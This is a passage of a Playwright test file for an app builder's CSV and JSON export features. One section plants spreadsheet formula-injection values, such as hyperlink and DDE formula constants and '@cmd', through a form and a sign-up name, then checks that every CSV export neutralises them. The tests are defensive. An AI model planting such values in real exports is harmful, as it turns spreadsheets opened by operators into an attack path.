        await startServerWithSchema({
          name: 'export-regression-json',
          auth: { strategies: [{ type: 'emailAndPassword' }] },
          tables: [
            {
              name: 'products',
              fields: [
                { name: 'name', type: 'single-line-text' },
                { name: 'sku', type: 'single-line-text' },
                { name: 'price', type: 'number' },
              ],
            },
          ],
          pages: [
            {
              name: 'products-list',
              path: '/products',
              meta: { lang: 'en-US', title: 'Products', description: 'Products catalog' },
              components: [
                {
                  type: 'button',
                  content: 'Export JSON',
                  action: {
                    type: 'fetch',
                    mode: 'download',
                    url: '/api/tables/products/export?format=json',
                    filename: 'products.json',
                  },
                },
                {
                  type: 'table',
                  props: { id: 'products-table' },
                  dataSource: { table: 'products', mode: 'list' },
                },
              ],
            },
          ],
        })
        await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

        await executeQuery([
          "INSERT INTO products (name, sku, price) VALUES ('Wireless Mouse', 'WM-001', 29)",
          "INSERT INTO products (name, sku, price) VALUES ('Keyboard', 'KB-002', 89)",
        ])

        await page.goto('/products')
        const [download] = await Promise.all([
          page.waitForEvent('download'),
          page.getByRole('button', { name: 'Export JSON' }).click(),
        ])
        const content = await download.path().then((p) => readFile(p!, 'utf-8'))
        const data = JSON.parse(content)
        expect(Array.isArray(data)).toBe(true)
        expect(data).toHaveLength(2)
      })

      await test.step('APP-CSV-JSON-EXPORT-002: Use field IDs in JSON export', async () => {
        const response = await request.get('/api/tables/products/export?format=json')
        expect(response.status()).toBe(200)
        const data = await response.json()
        expect(data[0]).toHaveProperty('name')
        expect(data[0]).toHaveProperty('sku')
        expect(data[0]).toHaveProperty('price')
      })

      // ── Server D: system-source selection export (APP-CSV-EXPORT-SELECTED-004) ──
      //
      // This one cannot ride on any server above, and not for want of trying:
      // its grid is fed by a READ ENDPOINT rather than a DB table, which is the
      // whole variable under test. It is also admin-gated — `/api/admin/*` — so
      // it needs its own bootstrapped admin, where every step above signs in an
      // ordinary user.

      await test.step('APP-CSV-EXPORT-SELECTED-004: A system-source selection export downloads the ticked rows without reaching an endpoint', async () => {
        await resetPublicSchema()
        await startServerWithSchema(
          {
            name: 'export-regression-system-source',
            auth: { strategies: [{ type: 'emailAndPassword' }] },
            tables: [{ name: 'articles', fields: [{ name: 'views', type: 'number' }] }],
            automations: [
              {
                name: 'nightly-digest',
                trigger: { type: 'cron', expression: '0 3 * * *', timezone: 'UTC' },
                actions: [
                  {
                    name: 'bumpViews',
                    type: 'record',
                    operator: 'update',
                    props: {
                      table: 'articles',
                      data: { views: 1 },
                      filter: {
                        conditions: [{ field: 'views', operator: 'greaterThanOrEqual', value: 0 }],
                      },
                    },
                  },
                ],
              },
              {
                name: 'weekly-digest',
                trigger: { type: 'cron', expression: '0 4 * * 1', timezone: 'UTC' },
                actions: [
                  {
                    name: 'bumpViewsWeekly',
                    type: 'record',
                    operator: 'update',
                    props: {
                      table: 'articles',
                      data: { views: 2 },
                      filter: {
                        conditions: [{ field: 'views', operator: 'greaterThanOrEqual', value: 0 }],
                      },
                    },
                  },
                ],
              },
            ],
            pages: [
              {
                id: 'automations',
                name: 'automations-list',
                path: '/automations',
                meta: { lang: 'en-US', title: 'Automations', description: 'Declared automations' },
                components: [
                  {
                    type: 'table',
                    props: { id: 'automations-table' },
                    dataSource: {
                      system: {
                        endpoint: '/api/admin/automations',
                        rowsKey: 'items',
                        idKey: 'name',
                      },
                    },
                    columns: [
                      { field: 'name', label: 'Name' },
                      { field: 'trigger', label: 'Trigger' },
                    ],
                    selection: { mode: 'multiple', showCheckboxes: true },
                    emptyMessage: 'No automations',
                  },
                ],
              },
            ],
          },
          { adminBootstrap: ADMIN_FOR_SYSTEM_SOURCE }
        )
        await signIn({
          email: ADMIN_FOR_SYSTEM_SOURCE.email,
          password: ADMIN_FOR_SYSTEM_SOURCE.password,
        })

        // Collected before the first navigation, so that a `window.location.href` assignment, which
        // leaves no other trace, is caught.
        const malformed: string[] = []
        page.on('request', (r) => {
          if (r.url().includes('/api/tables//')) malformed.push(r.url())
        })

        await page.goto('/automations')
        await waitForIslandReady(page, '[data-island="table"]')

        // Control: the grid is real and populated, so "nothing malformed was
        // requested" below cannot pass on a page that rendered no grid.
        await expect(page.getByRole('cell', { name: 'nightly-digest' })).toBeVisible()

        const rowCheckbox = page.getByRole('checkbox', { name: 'Select row 1', exact: true })
        await rowCheckbox.click()
        await expect(rowCheckbox).toBeChecked()

        const exportSelected = page.getByRole('button', { name: 'Export selected', exact: true })
        await expect(exportSelected).toBeEnabled()
        const [download] = await Promise.all([
          page.waitForEvent('download'),
          exportSelected.click(),
        ])

        // Named after the read endpoint's last segment, not a generic
        // `export.csv` — an operator exporting three grids must tell them apart.
        expect(download.suggestedFilename()).toMatch(/^automations-\d{4}-\d{2}-\d{2}\.csv$/)

        const content = await download.path().then((p) => readFile(p!, 'utf-8'))
        const lines = content.trim().split(/\r?\n/)
        expect(lines[0]).toBe('name,trigger')
        expect(lines).toHaveLength(2)
        expect(lines[1]).toBe('nightly-digest,cron')
        expect(content).not.toContain('weekly-digest')

        // A system source has no DB table, so `/api/tables/${name}/export`
        // collapses to `/api/tables//export`, which routes nowhere.
        expect(malformed).toEqual([])
      })

      await test.step('APP-CSV-EXPORT-SELECTED-006: the Export selected label is read in the page language', async () => {
        await startServerWithSchema({
          name: 'test-app',
          auth: { strategies: [{ type: 'emailAndPassword' }] },
          languages: {
            default: 'fr',
            fallback: 'en',
            supported: [
              { code: 'fr', locale: 'fr-FR', label: 'Français', direction: 'ltr' },
              { code: 'en', locale: 'en-US', label: 'English', direction: 'ltr' },
            ],
          },
          tables: [{ name: 'contrats', fields: [{ name: 'reference', type: 'single-line-text' }] }],
          pages: [
            {
              name: 'contrats-list',
              path: '/contrats',
              meta: { lang: 'fr-FR', title: 'Contrats', description: 'Liste des contrats' },
              components: [
                {
                  type: 'table',
                  props: { id: 'contrats-table' },
                  dataSource: { table: 'contrats', mode: 'list' },
                  selection: { mode: 'multiple', showCheckboxes: true },
                },
              ],
            },
          ],
        })
        await createAuthenticatedUser({ email: 'fr-user@test.example', password: 'Pass1234!' })
        await executeQuery(["INSERT INTO contrats (reference) VALUES ('CT-001')"])
        await page.goto('/contrats')
        await waitForIslandReady(page, '[data-island="table"]')
        const gridRegion = page.locator('#contrats-table')
        await gridRegion
          .getByRole('row', { name: /CT-001/ })
          .getByRole('checkbox')
          .check()
        await expect(
          gridRegion.getByRole('button', { name: 'Exporter la sélection', exact: true })
        ).toHaveCount(1)
        await expect(
          gridRegion.getByRole('button', { name: 'Export selected', exact: true })
        ).toHaveCount(0)
      })

      // ── Server E: formula neutralisation on every CSV export road ──
      // (APP-CSV-EXPORT-FORMULA-001..005)
      //
      // One app exposes all five roads — a records table, a public contact
      // form, the users directory, and an operator grid fed by that directory —
      // with an administrator bootstrapped at boot.
      {
        const { companies, ids } =
          await test.step('APP-CSV-EXPORT-WORKFLOW-REGRESSION-2: a formula planted by a visitor reaches no CSV export as a live formula', async () => {
            await resetPublicSchema()
            await startServerWithSchema(
              {
                name: 'export-regression-formulas',
                auth: { strategies: [{ type: 'emailAndPassword' }] },
                tables: [
                  {
                    name: 'accounts',
                    fields: [
                      { name: 'reference', type: 'single-line-text' },
                      { name: 'company', type: 'single-line-text' },
                      { name: 'balance', type: 'number' },
                    ],
                  },
                  {
                    name: 'leads',
                    fields: [
                      { name: 'company', type: 'single-line-text' },
                      { name: 'message', type: 'long-text' },
                      { name: 'headcount', type: 'number' },
                    ],
                  },
                ],
                forms: [
                  {
                    id: 1,
                    name: 'contact',
                    title: 'Contact us',
                    submitTo: { table: 'leads' },
                    fields: [
                      { kind: 'table-field', column: 'company' },
                      { kind: 'table-field', column: 'message' },
                      { kind: 'table-field', column: 'headcount' },
                    ],
                  },
                ],
                pages: [
                  {
                    id: 'people',
                    name: 'people-list',
                    path: '/people',
                    meta: { lang: 'en-US', title: 'People', description: 'Registered accounts' },
                    components: [
                      {
                        type: 'table',
                        props: { id: 'people-table' },
                        dataSource: {
                          system: { endpoint: '/api/admin/users', rowsKey: 'users', idKey: 'id' },
                        },
                        columns: [
                          { field: 'name', label: 'Name' },
                          { field: 'email', label: 'Email' },
                        ],
                        selection: { mode: 'multiple', showCheckboxes: true },
                        emptyMessage: 'No accounts',
                      },
                    ],
                  },
                ],
              },
              { adminBootstrap: ADMIN_FOR_SYSTEM_SOURCE }
            )

            // AND: the visitor-controlled strings, planted through the front doors
            // before any operator signs in — an anonymous form submission and a
            // self-registration.
            const submission = await request.post('/api/forms/contact/submissions', {
              data: { company: FORMULA_HYPERLINK, message: FORMULA_DDE, headcount: -5 },
            })
            expect(submission.status()).toBe(201)
            await signUp({
              email: 'mallory@example.com',
              password: 'MalloryPass123!',
              name: FORMULA_HYPERLINK,
            })
            await signIn({
              email: ADMIN_FOR_SYSTEM_SOURCE.email,
              password: ADMIN_FOR_SYSTEM_SOURCE.password,
            })

            const companies: readonly (readonly [string, string])[] = [
              ['ACC-001', FORMULA_HYPERLINK],
              ['ACC-002', FORMULA_DDE],
              ['ACC-003', '+1'],
              ['ACC-004', '-1'],
              ['ACC-005', '@cmd'],
              ['ACC-006', '\tPadded Ltd'],
              ['ACC-007', '\rReturn Ltd'],
              ['ACC-008', 'Acme Corp'],
            ]
            const ids = new Map<string, string>()
            for (const [reference, company] of companies) {
              const created = await page.request.post('/api/tables/accounts/records', {
                data: { fields: { reference, company, balance: -5 } },
              })
              expect(created.status(), `seeding ${reference}`).toBe(201)
              ids.set(reference, String(((await created.json()) as { readonly id: unknown }).id))
            }
            return { companies, ids }
          })

        await test.step('APP-CSV-EXPORT-FORMULA-001: a records CSV export neutralises every leading formula character and leaves numbers alone', async () => {
          const response = await page.request.get(
            '/api/tables/accounts/export?format=csv&fields=reference,company,balance'
          )
          expect(response.status()).toBe(200)
          const lines = (await response.text()).split('\n').filter((line) => line !== '')
          expect(lines).toHaveLength(companies.length + 1)
          expect(lines).toContain(`ACC-001,${FORMULA_HYPERLINK_CELL},-5`)
          expect(lines).toContain(`ACC-002,${FORMULA_DDE_CELL},-5`)
          expect(lines).toContain(`ACC-003,'+1,-5`)
          expect(lines).toContain(`ACC-004,'-1,-5`)
          expect(lines).toContain(`ACC-005,'@cmd,-5`)
          expect(lines).toContain(`ACC-006,'\tPadded Ltd,-5`)
          expect(lines).toContain(`ACC-007,"'\rReturn Ltd",-5`)
          expect(lines).toContain('ACC-008,Acme Corp,-5')
          expect(lines.join('\n')).not.toContain("'-5")
        })

        await test.step('APP-CSV-EXPORT-FORMULA-002: an Export selected download neutralises a formula in the ticked rows', async () => {
          const response = await page.request.get(
            `/api/tables/accounts/export?format=csv&recordIds=${ids.get('ACC-001')}&fields=reference,company,balance`
          )
          expect(response.status()).toBe(200)
          const lines = (await response.text()).split('\n').filter((line) => line !== '')
          expect(lines).toHaveLength(2)
          expect(lines[1]).toBe(`ACC-001,${FORMULA_HYPERLINK_CELL},-5`)
        })

        await test.step('APP-CSV-EXPORT-FORMULA-003: a system-source grid selection export neutralises a formula the endpoint returned', async () => {
          await page.goto('/people')
          await waitForIslandReady(page, '[data-island="table"]')
          const plantedRow = page.getByRole('row').filter({ hasText: 'mallory@example.com' })
          await expect(plantedRow).toHaveCount(1)
          const checkbox = plantedRow.getByRole('checkbox')
          await checkbox.click()
          await expect(checkbox).toBeChecked()
          const [download] = await Promise.all([
            page.waitForEvent('download'),
            page.getByRole('button', { name: 'Export selected', exact: true }).click(),
          ])
          const content = await download.path().then((p) => readFile(p!, 'utf-8'))
          const lines = content.split('\n').filter((line) => line !== '')
          expect(lines).toHaveLength(2)
          expect(lines[1]).toBe(`${FORMULA_HYPERLINK_CELL},mallory@example.com`)
        })

        await test.step('APP-CSV-EXPORT-FORMULA-004: the operator users directory CSV neutralises a formula typed as a sign-up name', async () => {
          const response = await page.request.get('/api/admin/users?format=csv')
          expect(response.status()).toBe(200)
          const lines = (await response.text()).split(/\r?\n/).filter((line) => line !== '')
          const planted = lines.find((line) => line.includes('mallory@example.com'))
          expect(planted, 'the planted account is missing from the export').toBeDefined()
          expect(planted).toContain(`,mallory@example.com,${FORMULA_HYPERLINK_CELL},`)
        })

        await test.step('APP-CSV-EXPORT-FORMULA-005: a form submissions CSV export neutralises formulas an anonymous visitor submitted', async () => {
          const response = await page.request.get(
            '/api/admin/forms/contact/submissions/export?format=csv'
          )
          expect(response.status()).toBe(200)
          const lines = (await response.text()).split(/\r?\n/).filter((line) => line !== '')
          expect(lines).toHaveLength(2)
          expect(lines[0]).toBe('id,submitted_at,status,classification,company,message,headcount')
          const expectedTail = `,${FORMULA_HYPERLINK_CELL},${FORMULA_DDE_CELL},-5`
          expect(lines[1]?.slice(-expectedTail.length)).toBe(expectedTail)
        })
      }

      // ── Server F: the selection bar in the grid bottom bar ── (APP-CSV-EXPORT-SELECTED-007)
      {
        await test.step('APP-CSV-EXPORT-WORKFLOW-REGRESSION-3: a reader exports the rows they checked from the selection bar in the grid bottom bar', async () => {
          await resetPublicSchema()
          await startServerWithSchema(workshopQuotesApp)
          await createAuthenticatedUser({
            email: 'marion@atelier-leclerc.example',
            password: 'Pass1234!',
          })
          await executeQuery(WORKSHOP_QUOTES)
          await page.goto('/quotes')
          await waitForIslandReady(page, '[data-island="table"]')
        })

        await test.step('APP-CSV-EXPORT-SELECTED-007: the export sits in the bottom bar and downloads the checked rows', async () => {
          await page
            .getByRole('row', { name: /Q-2026-052/ })
            .getByRole('checkbox')
            .check()
          const selection = page
            .locator('nav[data-slot="data-table-pagination"]')
            .locator('[data-slot="data-table-bulk-actions"]')
          await expect(selection).toContainText('1 selected')
          await expect(page.locator('[data-slot="data-table-bulk-actions"]')).toHaveCount(1)
          const [download] = await Promise.all([
            page.waitForEvent('download'),
            selection.getByRole('button', { name: 'Export selected', exact: true }).click(),
          ])
          const content = await download.path().then((p) => readFile(p!, 'utf-8'))
          expect(content).toContain('Q-2026-052')
          expect(content).not.toContain('Q-2026-051')
        })
      }

      // ── Server G: `fields=` order and link names (APP-CSV-JSON-EXPORT-003, APP-CSV-EXPORT-006, -007) ──

      let supplierIds: readonly (string | number)[] = []

      await test.step('APP-CSV-JSON-EXPORT-003: a JSON export naming fields returns only those fields, in the order named', async () => {
        await resetPublicSchema()
        await startServerWithSchema(joineryQuotesApp)
        await createAuthenticatedAdmin({ email: 'marion@atelier-leclerc.example' })
        supplierIds = (await seedQuoteWithSuppliers(request)).supplierIds
        const rows = (await (
          await request.get('/api/tables/quotes/export?format=json&fields=amount,reference')
        ).json()) as readonly Readonly<Record<string, unknown>>[]
        expect(Object.keys(rows[0] ?? {}).filter((key) => key !== 'id')).toEqual([
          'amount',
          'reference',
        ])
        expect(rows[0]?.['reference']).toBe('DV-2026-0142')
        const all = (await (
          await request.get('/api/tables/quotes/export?format=json')
        ).json()) as readonly Readonly<Record<string, unknown>>[]
        expect(Object.keys(all[0] ?? {})).toEqual(
          expect.arrayContaining(['reference', 'amount', 'suppliers'])
        )
      })

      await test.step('APP-CSV-EXPORT-006: a CSV export naming fields writes its columns in the order named', async () => {
        const response = await request.get('/api/tables/quotes/export?fields=amount,reference')
        const [header, row] = (await response.text()).trimEnd().split('\n')
        expect(header).toBe('amount,reference')
        expect(row).toBe('1250.5,DV-2026-0142')
      })

      await test.step('APP-CSV-EXPORT-007: a CSV export prints a link to several records as their names, while the JSON export keeps their ids', async () => {
        const csv = await request.get('/api/tables/quotes/export?fields=reference,suppliers')
        const [header = '', row = ''] = (await csv.text()).trimEnd().split('\n')
        expect(header).toBe('reference,suppliers')
        const suppliersCell = row.slice('DV-2026-0142,'.length)
        expect(suppliersCell).toContain('Scierie du Hainaut')
        expect(suppliersCell).toContain('Quincaillerie Morel')
        expect(suppliersCell).not.toMatch(/^"?\d+(, ?\d+)*"?$/)
        const rows = (await (
          await request.get('/api/tables/quotes/export?format=json&fields=reference,suppliers')
        ).json()) as readonly { readonly suppliers?: readonly unknown[] }[]
        expect((rows[0]?.suppliers ?? []).map(String).toSorted()).toEqual(
          supplierIds.map(String).toSorted()
        )
      })

      // ── Server H: Export selected for a reader of no field (APP-CSV-EXPORT-SELECTED-008) ──

      await test.step('APP-CSV-EXPORT-SELECTED-008: a reader who may read no field exports the ticked rows under a header of the system columns', async () => {
        await resetPublicSchema()
        await startServerWithSchema(siteVisitsGridApp)
        await executeQuery(
          `INSERT INTO site_visits (visit_day, address, crew_size) VALUES
            ('2026-10-21', '14 rue des Tanneurs Rêveurs, Sablé', 3),
            ('2026-10-23', '2 place du Marché aux Nuages, Sablé', 2),
            ('2026-10-27', '9 chemin des Saules Bavards, Parcé', 4)`
        )
        const stored = await executeQuery(`SELECT id FROM site_visits ORDER BY id`)
        const ids = new Set(stored.rows.map((row) => String(row.id)))
        await createAuthenticatedViewer({ email: 'apprenti@atelier-leclerc.example' })
        await page.goto('/site-visits')
        await expect(page.locator('tbody tr[data-row-id]')).toHaveCount(3)
        await page.getByRole('checkbox', { name: 'Select row 1', exact: true }).click()
        await page.getByRole('checkbox', { name: 'Select row 2', exact: true }).click()
        const [download] = await Promise.all([
          page.waitForEvent('download'),
          page.getByRole('button', { name: 'Export selected' }).click(),
        ])
        const content = await download.path().then((p) => readFile(p!, 'utf-8'))
        const [header = '', ...lines] = content.trimEnd().split('\n')
        expect(header).toBe('id,createdAt,updatedAt')
        expect(lines).toHaveLength(2)
        const exported = lines.map((line) => line.split(',')[0] ?? '')
        expect(exported.every((id) => ids.has(id))).toBe(true)
        expect(new Set(exported).size).toBe(2)
        expect(content).not.toContain('Tanneurs')
      })
    }
  )
})

// ============================================================================
// The selection bar lives in the grid's bottom bar (APP-CSV-EXPORT-SELECTED-007)
//
// Checking rows replaces the left half of the grid's bottom bar
// (`nav[data-slot="data-table-pagination"]`) with the selection bar
// (`[data-slot="data-table-bulk-actions"]`): the count, then Export selected.
// Nothing is drawn above the grid for a selection.
// ============================================================================

const workshopQuotesApp = {
  name: 'joinery-quotes-export',
  auth: { strategies: [{ type: 'emailAndPassword' }] },
  tables: [
    {
      name: 'quotes',
      fields: [
        { name: 'reference', type: 'single-line-text' },
        { name: 'client', type: 'single-line-text' },
        { name: 'amount', type: 'decimal' },
      ],
    },
  ],
  pages: [
    {
      name: 'quotes',
      path: '/quotes',
      meta: { lang: 'en-GB', title: 'Quotes', description: 'Every quote the workshop sent' },
      components: [
        {
          type: 'table',
          props: { id: 'quotes-table' },
          dataSource: { table: 'quotes' },
          pagination: { pageSize: 25 },
          selection: { mode: 'multiple' },
        },
      ],
    },
  ],
} as const

const WORKSHOP_QUOTES = [
  `INSERT INTO quotes (reference, client, amount) VALUES
    ('Q-2026-051', 'Boulangerie Fournier', 4850),
    ('Q-2026-052', 'Cabinet Morel', 12600),
    ('Q-2026-053', 'Hôtel des Halles Enchantées', 7320)`,
]

test.describe('US-PAGES-DATA-COMPONENTS-CSV-IMPORT-EXPORT-002: Export Workflow — the selection bar', () => {
  test(
    'APP-CSV-EXPORT-SELECTED-007: Export selected sits in the selection bar inside the grid bottom bar, after the count, and nothing is drawn above the grid',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: three quotes in a paginated, selectable grid
      await startServerWithSchema(workshopQuotesApp)
      await createAuthenticatedUser({
        email: 'marion@atelier-leclerc.example',
        password: 'Pass1234!',
      })
      await executeQuery(WORKSHOP_QUOTES)
      await page.goto('/quotes')
      await waitForIslandReady(page, '[data-island="table"]')
      await expect(page.getByRole('row', { name: /Q-2026-051/ })).toBeVisible()

      // WHEN: the joiner checks two quotes
      await page
        .getByRole('row', { name: /Q-2026-051/ })
        .getByRole('checkbox')
        .check()
      await page
        .getByRole('row', { name: /Q-2026-053/ })
        .getByRole('checkbox')
        .check()

      // THEN: the selection bar is inside the bottom bar, and Export selected follows the count
      const bottomBar = page.locator('nav[data-slot="data-table-pagination"]')
      const selection = bottomBar.locator('[data-slot="data-table-bulk-actions"]')
      await expect(selection).toBeVisible()
      await expect(selection).toContainText('2 selected')
      const exportSelected = selection.getByRole('button', { name: 'Export selected', exact: true })
      await expect(exportSelected).toBeVisible()

      // AND: no selection bar and no Export selected are drawn anywhere else
      await expect(page.locator('[data-slot="data-table-bulk-actions"]')).toHaveCount(1)
      await expect(page.getByRole('button', { name: 'Export selected', exact: true })).toHaveCount(
        1
      )

      // WHEN: the joiner exports the selection
      const [download] = await Promise.all([page.waitForEvent('download'), exportSelected.click()])

      // THEN: the file holds the two checked quotes and not the third
      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      expect(content).toContain('Q-2026-051')
      expect(content).toContain('Q-2026-053')
      expect(content).not.toContain('Q-2026-052')
    }
  )
})
